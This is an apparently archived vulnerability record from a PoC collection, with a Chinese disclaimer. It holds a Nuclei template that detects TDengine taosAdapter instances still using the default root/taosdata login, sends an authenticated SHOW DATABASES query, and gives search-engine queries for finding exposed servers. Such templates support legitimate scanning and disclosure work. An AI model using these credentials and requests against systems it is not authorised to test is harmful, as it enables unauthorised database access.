---
title: 'tdengine-default-login: TDengine taosAdapter - Default Login'
cve: ''
severity: 高危
type: ''
vendor: tdengine
product: tdengine
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tdengine/tdengine-default-login.yaml
biupoc_url: https://poc.biu.life/ti/e8D3eBb7qeNVFr4spgm3cpaoPW111xcjrtC2F2-h2gsJRrTgje67VFbLGdyhoIfwvN0V3-6u9qE8aRUtT3aUOxYAQxSkYXy6
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tdengine/tdengine-default-login.yaml
---

# tdengine-default-login: TDengine taosAdapter - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/e8D3eBb7qeNVFr4spgm3cpaoPW111xcjrtC2F2-h2gsJRrTgje67VFbLGdyhoIfwvN0V3-6u9qE8aRUtT3aUOxYAQxSkYXy6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tdengine
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

TDengine contains a default login caused by the built-in root superuser keeping the password taosdata until it is changed, letting remote attackers authenticate to the taosAdapter REST API and run arbitrary SQL against every database.

## PoC

```yaml
id: tdengine-default-login

info:
  name: TDengine taosAdapter - Default Login
  author: s4e-io
  severity: high
  description: |
    TDengine contains a default login caused by the built-in root superuser keeping the password taosdata until it is changed, letting remote attackers authenticate to the taosAdapter REST API and run arbitrary SQL against every database.
  reference:
    - https://docs.tdengine.com/tdengine-reference/client-libraries/rest-api/
    - https://docs.tdengine.com/security-guide/user/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 2
    vendor: tdengine
    product: tdengine
    shodan-query: http.html:"no auth info input"
    fofa-query: body="no auth info input" || title="TDengine"
  tags: tdengine,default-login

variables:
  username: "root"
  password: "taosdata"

flow: http(1) && http(2)

http:
  - raw:
      - |
        POST /rest/sql HTTP/1.1
        Host: {{Hostname}}
        Content-Type: text/plain

        SHOW DATABASES

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"code\"\\s*:\\s*4357", body)'
          - 'contains(body, "no auth info input")'
          - 'contains(content_type, "json")'
          - 'status_code == 401'
        condition: and
        internal: true

  - raw:
      - |
        POST /rest/sql HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ":" + password)}}
        Content-Type: text/plain

        SHOW DATABASES

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"code\"\\s*:\\s*0\\s*,", body)'
          - 'contains_all(body, "\"column_meta\"", "\"data\"")'
          - 'contains(content_type, "json")'
          - 'status_code == 200'
        condition: and
# digest: 4b0a004830460221008df814e556e4d491d03ec597304687030baaf4a07f7f9d2eeb09ca99ebdf816b022100fa3ef8b6d9aafe51efa8311b87924511f9aa7fd9e4d9970f8d49dccbc7ee85be:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_tdengine-default-login-tdengine-taosadapter-default-login.yaml`](../../pocs/2026/2026_tdengine-default-login-tdengine-taosadapter-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/tdengine/tdengine-default-login.yaml
